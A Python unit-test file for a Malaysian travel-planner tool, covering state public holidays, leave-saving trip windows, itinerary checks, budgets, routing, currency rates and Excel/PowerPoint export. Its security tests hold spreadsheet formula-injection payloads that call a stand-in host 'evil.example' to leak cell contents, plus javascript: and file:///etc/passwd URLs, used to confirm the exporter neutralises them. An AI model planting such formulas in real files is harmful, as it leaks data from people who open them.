"""Smoke tests for the bundled scripts. Run: python -m unittest discover -s tests -v"""
import json
import subprocess
import sys
import tempfile
import unittest
from datetime import date
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
SKILL = ROOT / "malaysian-travel-planner"
SCRIPTS = SKILL / "scripts"
EXAMPLE = SKILL / "examples" / "osaka-kyoto-5d.json"
sys.path.insert(0, str(SCRIPTS))

import holidays  # noqa: E402
from common import balanced_chunks, load_json  # noqa: E402


def run(*args):
    return subprocess.run([sys.executable, *args], cwd=SCRIPTS, capture_output=True, text=True, check=True).stdout


class HolidayTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.hdata, cls.peaks = holidays.load_data()

    def cal(self, state):
        return holidays.StateCalendar(self.hdata, state)

    def test_data_files_valid(self):
        for h in self.hdata["holidays"]:
            date.fromisoformat(h["date"])
            self.assertTrue(h["states"] == "ALL" or set(h["states"]) <= set(self.hdata["states"]), h)
            for k in ("en", "zh", "ms", "status"):
                self.assertIn(k, h)
        for p in self.peaks["periods"]:
            self.assertLessEqual(date.fromisoformat(p["start"]), date.fromisoformat(p["end"]))
            self.assertIn(p["level"], holidays.LEVEL_POINTS)
            self.assertIn(p["country"], self.peaks["countries"])

    def test_sunday_replacement_sat_sun_state(self):
        # CNY day 2 = Sun 7 Feb 2027 -> Mon 8 Feb replacement in Selangor
        self.assertIn(date(2027, 2, 8), self.cal("SGR").holidays)

    def test_chained_replacement(self):
        # Awal Muharram Sun 6 Jun, Agong Mon 7 Jun -> replacement Tue 8 Jun
        self.assertIn(date(2027, 6, 8), self.cal("KUL").holidays)

    def test_friday_replacement_fri_sat_state(self):
        # Thaipusam Fri 22 Jan 2027 in Kedah -> Sunday 24 Jan
        cal = self.cal("KDH")
        self.assertIn(date(2027, 1, 24), cal.holidays)
        self.assertTrue(cal.is_off(date(2027, 1, 22)))
        self.assertFalse(cal.is_off(date(2027, 1, 31)))  # Sunday is a workday in Kedah

    def test_state_exclusions(self):
        self.assertNotIn(date(2027, 1, 1), self.cal("JHR").holidays)
        self.assertIn(date(2027, 1, 1), self.cal("SGR").holidays)
        self.assertNotIn(date(2027, 10, 28), self.cal("SWK").holidays)

    def test_check_raya_trip(self):
        a = holidays.analyse(self.cal("SGR"), self.peaks, "JP", date(2027, 3, 10), date(2027, 3, 14), "en")
        self.assertEqual(a["leave_needed"], 1)
        self.assertEqual(a["leave_dates"], ["2027-03-12"])
        self.assertIn(a["price_impact"], ("high", "very_high"))
        self.assertTrue(a["school_holidays"])

    def test_windows_respect_leave_budget(self):
        res = holidays.find_windows(self.cal("SGR"), self.peaks, "JP", date(2027, 1, 1), date(2027, 6, 30),
                                    leave=3, days=None, top=5, lang="en")
        self.assertTrue(res)
        for w in res:
            self.assertLessEqual(w["leave_needed"], 3)
        self.assertGreaterEqual(res[0]["total_days"], 9)

    def test_state_alias(self):
        self.assertEqual(holidays.resolve_state("Penang", self.hdata["states"]), "PNG")
        self.assertEqual(holidays.resolve_state("kl", self.hdata["states"]), "KUL")

    def test_cli_json(self):
        out = run("holidays.py", "check", "--state", "Selangor", "--country", "KR",
                  "--start", "2027-09-13", "--end", "2027-09-18", "--json", "--lang", "zh")
        js = json.loads(out)
        self.assertTrue(any("Chuseok" in e["name"] or "中秋" in e["name"] for e in js["destination_events"]))


class TripJsonAndHacksTests(unittest.TestCase):
    def test_trip_json_block(self):
        out = run("holidays.py", "check", "--state", "SGR", "--country", "JP", "--start", "2027-03-10",
                  "--end", "2027-03-14", "--trip-json", "--lang", "en")
        ha = json.loads(out)["holiday_analysis"]
        for k in ("summary", "price_impact", "leave_needed", "leave_dates", "weekend", "my_holidays",
                  "school_holidays", "alternatives"):
            self.assertIn(k, ha)
        self.assertEqual(len(ha["alternatives"]), 3)
        for a in ha["alternatives"]:
            self.assertFalse(a["start"] <= "2027-03-14" and "2027-03-10" <= a["end"], "alternative overlaps trip")

    def test_hacks_quality(self):
        hdata, peaks = holidays.load_data()
        res = holidays.leave_hacks(hdata, peaks, ["SGR"], 2027, 4, "en")["SGR"]
        self.assertTrue(res)
        for w in res:
            self.assertGreaterEqual(w["leave_needed"], 1)
            self.assertGreaterEqual(w["efficiency"], 2.5)
            self.assertTrue(w["public_holidays"])
        starts = {(w["start"], w["end"]) for w in res}
        self.assertIn(("2027-10-28", "2027-10-31"), starts)  # Deepavali Thu + Fri leave

    def test_hacks_markdown(self):
        out = run("holidays.py", "hacks", "--year", "2027", "--state", "KDH", "--lang", "en")
        self.assertIn("Kedah", out)
        self.assertIn("Fri-Sat", out)


class CheckTripTests(unittest.TestCase):
    def setUp(self):
        self.trip = load_json(EXAMPLE)

    def check(self, trip):
        import check_trip
        return check_trip.check(trip, date(2026, 11, 19))

    def test_example_is_clean(self):
        errors, _ = self.check(self.trip)
        self.assertEqual(errors, [])

    def test_inverted_fx(self):
        self.trip["fx"]["rate_myr_per_unit"] = 34.5
        errors, _ = self.check(self.trip)
        self.assertTrue(any("inverted" in e for e in errors), errors)

    def test_closed_weekday_conflict(self):
        item = self.trip["itinerary"][1]["items"][1]  # Thursday 2027-03-11
        item["closed"] = "Closed on Thursdays"
        item["open_ok"] = True
        errors, _ = self.check(self.trip)
        self.assertTrue(any("Thu" in e and "closed" in e for e in errors), errors)

    def test_diet_conflict(self):
        self.trip["meta"]["preferences"]["diet"] = "halal"
        errors, warns = self.check(self.trip)
        self.assertTrue(any("contains-pork" in e for e in errors))

    def test_one_recommended_flight(self):
        for f in self.trip["flights"]:
            f["recommended"] = True
        errors, _ = self.check(self.trip)
        self.assertTrue(any("exactly one flight" in e for e in errors))

    def test_over_budget(self):
        self.trip["meta"]["budget_myr_pp"] = 2000
        _, warns = self.check(self.trip)
        self.assertTrue(any("over the stated" in w for w in warns))


class CalendarTests(unittest.TestCase):
    def test_calendar_model(self):
        from common import calendar_model
        months = calendar_model(load_json(EXAMPLE))
        self.assertEqual(len(months), 1)
        days = [d for wk in months[0]["weeks"] for d in wk if d]
        self.assertEqual(len(days), 31)
        trip = [d for d in days if d["trip"]]
        self.assertEqual(len(trip), 5)
        self.assertEqual([d["date"].day for d in trip if d["leave"]], [12])
        self.assertEqual([d["date"].day for d in trip if d["holiday"]], [10, 11])


class MuslimFamilyTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.hdata, cls.peaks = holidays.load_data()

    def test_raya_day1_abroad_ranked_lower(self):
        cal = holidays.StateCalendar(self.hdata, "PNG")
        res = holidays.find_windows(cal, self.peaks, "KR", date(2027, 3, 1), date(2027, 4, 30), 3, 6, 6, "en",
                                    muslim=True, family=True)
        self.assertEqual(res[0]["start"], "2027-03-11")
        bad = [w for w in res if w["start"] == "2027-03-05"]
        self.assertTrue(bad and bad[0]["muslim_conflict"] >= 2)

    def test_school_days_missed(self):
        cal = holidays.StateCalendar(self.hdata, "PNG")
        self.assertEqual(cal.school_days_missed(date(2027, 3, 11), date(2027, 3, 16)), 2)  # 15, 16 Mar

    def test_allow_overlap_returns_more(self):
        cal = holidays.StateCalendar(self.hdata, "PNG")
        a = holidays.find_windows(cal, self.peaks, "KR", date(2027, 3, 1), date(2027, 4, 30), 3, 6, 6, "en")
        b = holidays.find_windows(cal, self.peaks, "KR", date(2027, 3, 1), date(2027, 4, 30), 3, 6, 6, "en",
                                  allow_overlap=True)
        self.assertGreaterEqual(len(b), len(a))


class ChildBudgetTests(unittest.TestCase):
    def test_per_multiplier(self):
        from common import per_multiplier, travelers_text
        meta = {"travelers": {"adults": 2, "children": 1, "seniors": 1, "children_ages": [7]}}
        self.assertEqual(per_multiplier("person", meta), 4)
        self.assertEqual(per_multiplier("adult", meta), 3)
        self.assertEqual(per_multiplier("child", meta), 1)
        self.assertEqual(per_multiplier("group", meta), 1)
        self.assertEqual(travelers_text(meta, "en"), "2 adults, 1 child (7), 1 senior")

    def test_excel_child_formula(self):
        from openpyxl import load_workbook
        seoul = SKILL / "examples" / "seoul-6d-family-halal.json"
        with tempfile.TemporaryDirectory() as tmp:
            x = Path(tmp) / "s.xlsx"
            run("make_excel.py", str(seoul), str(x))
            wb = load_workbook(x)
            self.assertIn("ADULTS", wb.defined_names)
            self.assertIn("KIDS", wb.defined_names)

    def test_fmt_rate_precision(self):
        from common import fmt_rate
        self.assertIn("RM 0.00306", fmt_rate(0.00306, "KRW"))
        self.assertIn("RM 0.000172", fmt_rate(0.000172, "VND"))

    def test_friday_prayer_warning(self):
        import check_trip
        trip = load_json(SKILL / "examples" / "seoul-6d-family-halal.json")
        _, warns = check_trip.check(trip, date(2026, 11, 19))
        self.assertFalse(any("Friday" in w for w in warns))
        for it in trip["itinerary"][1]["items"]:
            it["name"] = it["name"].replace("Mosque", "Park").replace("prayer", "walk").replace("Jumu'ah", "Stroll")
            it["notes"] = ""
        _, warns = check_trip.check(trip, date(2026, 11, 19))
        self.assertTrue(any("Friday" in w for w in warns))

    def test_destination_peaks_cover_new_countries(self):
        peaks = load_json(SKILL / "data" / "destination_peaks.json")
        for c in ("SG", "ID", "HK", "FI", "NO", "SE", "DK", "IS", "AU"):
            self.assertIn(c, peaks["countries"])
            self.assertTrue(any(p["country"] == c for p in peaks["periods"]))
        for c in peaks["countries"]:
            pass


class ReviewRegressionTests(unittest.TestCase):
    """One test per code-review finding."""

    def setUp(self):
        self.trip = load_json(EXAMPLE)

    def check(self, trip):
        import check_trip
        return check_trip.check(trip, date(2026, 11, 19))

    def test_definite_two_day_closure_is_error(self):
        item = self.trip["itinerary"][0]["items"][2]  # Wed 2027-03-10
        item.update(closed="Wed/Thu", open_ok=True)
        errors, _ = self.check(self.trip)
        self.assertTrue(any("Wed/Thu" in e for e in errors), errors)

    def test_check_word_does_not_downgrade(self):
        item = self.trip["itinerary"][0]["items"][2]
        item.update(closed="Wednesday (check website)", open_ok=True)
        errors, _ = self.check(self.trip)
        self.assertTrue(errors)

    def test_hedged_closure_is_warning(self):
        item = self.trip["itinerary"][0]["items"][2]
        item.update(closed="Monday (most sources; one says Wednesday)", open_ok=True)
        errors, warns = self.check(self.trip)
        self.assertFalse(any("one says" in e for e in errors))
        self.assertTrue(any("one says" in w for w in warns))

    def test_open_ok_check_warns(self):
        self.trip["itinerary"][0]["items"][2]["open_ok"] = "check"
        _, warns = self.check(self.trip)
        self.assertTrue(any("not verified" in w for w in warns))

    def test_string_cost_is_error_and_ppt_survives(self):
        self.trip["itinerary"][0]["items"][0]["cost_local"] = "free"
        errors, _ = self.check(self.trip)
        self.assertTrue(any("cost_local" in e for e in errors))
        self._build(self.trip)

    def test_zero_budget_builds(self):
        for b in self.trip["budget"]:
            b["amount"] = 0
        _, warns = self.check(self.trip)
        self.assertTrue(any("RM 0" in w for w in warns))
        self._build(self.trip)

    def test_null_halal_source_builds(self):
        self.trip["food"][0]["halal_source"] = None
        self._build(self.trip)

    def _build(self, trip):
        with tempfile.TemporaryDirectory() as tmp:
            j = Path(tmp) / "t.json"
            j.write_text(json.dumps(trip, ensure_ascii=False), encoding="utf-8")
            run("make_excel.py", str(j), str(Path(tmp) / "t.xlsx"))
            run("make_ppt.py", str(j), str(Path(tmp) / "t.pptx"))

    def test_calendar_shows_replacement_outside_trip(self):
        from common import calendar_model
        t = self.trip
        t["meta"]["start_date"], t["meta"]["end_date"] = "2027-02-01", "2027-02-05"
        t["holiday_analysis"].update(state="SGR", my_holidays=[], leave_dates=[], school_holidays=[])
        days = {d["date"].day: d for wk in calendar_model(t)[0]["weeks"] for d in wk if d}
        self.assertTrue(days[8]["holiday"])  # CNY replacement Mon 8 Feb

    def test_alternatives_never_in_past(self):
        hdata, peaks = holidays.load_data()
        cal = holidays.StateCalendar(hdata, "SGR")
        alts = holidays.alternatives_for(cal, peaks, "JP", date(2027, 3, 20), date(2027, 3, 24), "en", 3, 2,
                                         today=date(2027, 3, 1))
        self.assertTrue(alts)
        self.assertTrue(all(a["start"] > "2027-03-01" for a in alts))

    def test_manual_rate_has_no_fake_date(self):
        js = json.loads(run("fx.py", "VND", "--rate", "0.0001754", "--json"))
        self.assertEqual(js["rate_date"], "")
        self.assertAlmostEqual(js["rate_myr_per_unit"], 0.0001754)

    def test_muslim_friendly_warns_on_pork_free(self):
        self.trip["meta"]["preferences"]["diet"] = "muslim-friendly"
        for f in self.trip["food"]:
            f["halal"] = "no-pork"
        _, warns = self.check(self.trip)
        self.assertTrue(any("'no-pork' for a 'muslim-friendly'" in w for w in warns))


class SecurityTests(unittest.TestCase):
    """Text in trip.json comes from web pages, so treat it as hostile."""

    def test_formula_injection_neutralised(self):
        from openpyxl import load_workbook
        trip = load_json(EXAMPLE)
        trip["itinerary"][0]["items"][2]["name"] = '=HYPERLINK("http://evil.example/?"&A1,"Discount")'
        trip["sources"][0]["url"] = '=WEBSERVICE("http://evil.example")'
        trip["meta"]["title"] = "=1+1"
        with tempfile.TemporaryDirectory() as tmp:
            j, x = Path(tmp) / "t.json", Path(tmp) / "t.xlsx"
            j.write_text(json.dumps(trip, ensure_ascii=False), encoding="utf-8")
            run("make_excel.py", str(j), str(x))
            run("make_ppt.py", str(j), str(Path(tmp) / "t.pptx"))
            wb = load_workbook(x)
            for ws in wb.worksheets:
                for row in ws.iter_rows():
                    for c in row:
                        if c.data_type == "f":
                            self.assertNotRegex(str(c.value), "HYPERLINK|WEBSERVICE|^=1\\+1$")

    def test_only_http_links(self):
        from common import safe_url
        self.assertEqual(safe_url("https://maps.google.com/x"), "https://maps.google.com/x")
        for bad in ("javascript:alert(1)", "file:///etc/passwd", "data:text/html,x", "=WEBSERVICE(1)", None, ""):
            self.assertIsNone(safe_url(bad))

    def test_real_formulas_still_work(self):
        from openpyxl import load_workbook
        with tempfile.TemporaryDirectory() as tmp:
            x = Path(tmp) / "t.xlsx"
            run("make_excel.py", str(EXAMPLE), str(x))
            formulas = [c.value for ws in load_workbook(x).worksheets for row in ws.iter_rows()
                        for c in row if c.data_type == "f"]
            self.assertTrue(any("*FX" in f for f in formulas))
            self.assertTrue(any("PAX" in f for f in formulas))


FAKE_COUNTRY = {
    "code": "JP", "currency": "JPY",
    "fare_ballpark_myr": {"lcc_return": [1000, 1400], "fsc_return": [1800, 2400]},
    "seasons": {str(m): {"rating": 5 if m in (4, 11) else 2 if m == 6 else 3, "zh": f"{m}月", "en": f"m{m}"}
                for m in range(1, 13)},
    "daily_cost_local": {"mid": {"food": 6000, "transport": 1500, "activities": 2500}},
    "hotel_per_night_local": {"mid": 16000},
    "transport": {"ride_hailing": ["GO"], "metro_cities": ["Osaka", "Kyoto"], "metro_fare_local": [180, 250],
                  "taxi": {"flag_local": 500, "per_km_local": 400}},
}


class LongWeekendReasonTests(unittest.TestCase):
    def test_saturday_holiday_is_not_a_long_weekend(self):
        hdata, peaks = holidays.load_data()
        cal = holidays.StateCalendar(hdata, "SGR")
        a = holidays.analyse(cal, peaks, None, date(2027, 4, 29), date(2027, 5, 3), "en")
        self.assertTrue(any("no long weekend" in r for r in a["reasons"]), a["reasons"])
        self.assertEqual(a["price_impact"], "low")

    def test_monday_holiday_makes_long_weekend(self):
        hdata, peaks = holidays.load_data()
        cal = holidays.StateCalendar(hdata, "SGR")
        a = holidays.analyse(cal, peaks, None, date(2027, 5, 13), date(2027, 5, 18), "en")
        self.assertTrue(any("3-day break 5/15-5/17" in r for r in a["reasons"]), a["reasons"])


class SuggestTests(unittest.TestCase):
    def test_months_ranking_avoids_raya_and_school(self):
        import suggest
        res = suggest.suggest("SGR", "JP", [3, 4, 5], 2027, 5, 3, "en", today=date(2026, 12, 2))
        self.assertTrue(res["recommended"])
        for w in res["recommended"]:
            self.assertLessEqual(w["leave_needed"], 3)
            self.assertFalse(w["school_holidays"])
        self.assertTrue(any(w["price_score"] >= 4 for w in res["avoid"]))
        self.assertEqual(len(res["calendar"]), 31 + 30 + 31)

    def test_season_prefers_good_months(self):
        import suggest
        from unittest import mock
        with mock.patch.object(suggest, "load_country", return_value=FAKE_COUNTRY):
            res = suggest.suggest("SGR", "JP", [4, 6], 2027, 5, 5, "en", today=date(2026, 12, 2))
        self.assertTrue(all(w["start"].startswith("2027-04") for w in res["recommended"][:2]))

    def test_budget_model(self):
        import suggest
        b = suggest.estimate_budget(FAKE_COUNTRY, 5, "mid", 2, 1, 0.03, "high", "lcc", "en")
        fl = [x for x in b["lines"] if x["category"] == "flight"]
        self.assertEqual(fl[0]["amount"], round(1200 * 1.35))
        self.assertEqual(fl[1]["per"], "child")
        lo, hi = b["per_person_myr"]
        self.assertLess(lo, hi)
        # hotel: 4 nights x 1 room (3 people with a child fit one room)
        hotel = [x for x in b["lines"] if x["category"] == "hotel"][0]
        self.assertEqual(hotel["qty"], 4)


class RouteTests(unittest.TestCase):
    def test_mode_rules(self):
        import route
        m = lambda km, **k: route.choose_mode(km, FAKE_COUNTRY, k.get("city", "Osaka"), k.get("hour", 12),
                                              k.get("party", 2), k.get("kids", False), False, "normal",
                                              k.get("luggage", False), "en")["mode"]
        self.assertEqual(m(0.5), "walk")
        self.assertEqual(m(4.0), "metro")
        self.assertEqual(m(4.0, hour=23), "ride")
        self.assertEqual(m(4.0, city="Nara-machi"), "ride")
        self.assertEqual(m(0.5, luggage=True), "ride")
        self.assertEqual(m(60), "intercity")

    def test_reorder_fixes_zigzag_and_keeps_anchors(self):
        import route
        meta = {"travelers": {"adults": 2}, "preferences": {}, "language": "en"}
        day = {"day": 2, "city": "Osaka", "items": [
            {"time": "09:00", "name": "Hotel", "category": "hotel", "lat": 34.665, "lng": 135.501},
            {"time": "10:00", "name": "North", "category": "attraction", "lat": 34.705, "lng": 135.49},
            {"time": "12:00", "name": "South", "category": "attraction", "lat": 34.652, "lng": 135.506},
            {"time": "14:00", "name": "North2", "category": "shopping", "lat": 34.703, "lng": 135.496},
            {"time": "16:00", "name": "South2", "category": "shopping", "lat": 34.655, "lng": 135.505},
        ]}
        items, before, after = route.plan_day(day, FAKE_COUNTRY, meta, "en", True)
        self.assertLess(after, before)
        self.assertEqual(items[0]["name"], "Hotel")
        self.assertEqual([x["time"] for x in items], ["09:00", "10:00", "12:00", "14:00", "16:00"])
        self.assertTrue(all("to_next" in x for x in items[:-1]))


class FxTests(unittest.TestCase):
    def test_manual_rate(self):
        js = json.loads(run("fx.py", "JPY", "--rate", "0.03", "--amount", "10000", "--json"))
        self.assertAlmostEqual(js["amount_myr"], 300.0)
        self.assertAlmostEqual(js["units_per_myr"], 33.3333, places=3)


class OutputTests(unittest.TestCase):
    def test_generate_excel_and_ppt(self):
        from openpyxl import load_workbook
        from pptx import Presentation
        with tempfile.TemporaryDirectory() as tmp:
            x, p = Path(tmp) / "t.xlsx", Path(tmp) / "t.pptx"
            run("make_excel.py", str(EXAMPLE), str(x))
            run("make_ppt.py", str(EXAMPLE), str(p))
            wb = load_workbook(x)
            self.assertIn("FX", wb.defined_names)
            self.assertIn("PAX", wb.defined_names)
            self.assertGreaterEqual(len(wb.worksheets), 8)
            prs = Presentation(p)
            trip = load_json(EXAMPLE)
            self.assertGreaterEqual(len(prs.slides), 5 + len(trip["itinerary"]))

    def test_invalid_trip_rejected(self):
        with tempfile.TemporaryDirectory() as tmp:
            bad = Path(tmp) / "bad.json"
            bad.write_text(json.dumps({"meta": {"language": "zh"}}), encoding="utf-8")
            r = subprocess.run([sys.executable, "make_excel.py", str(bad), str(Path(tmp) / "o.xlsx")],
                               cwd=SCRIPTS, capture_output=True, text=True)
            self.assertNotEqual(r.returncode, 0)
            self.assertIn("fx.currency", r.stderr)

    def test_balanced_chunks(self):
        self.assertEqual([len(c) for c in balanced_chunks(list(range(9)), 8)], [5, 4])
        self.assertEqual([len(c) for c in balanced_chunks(list(range(8)), 8)], [8])
        self.assertEqual(balanced_chunks([], 8), [])


if __name__ == "__main__":
    unittest.main()
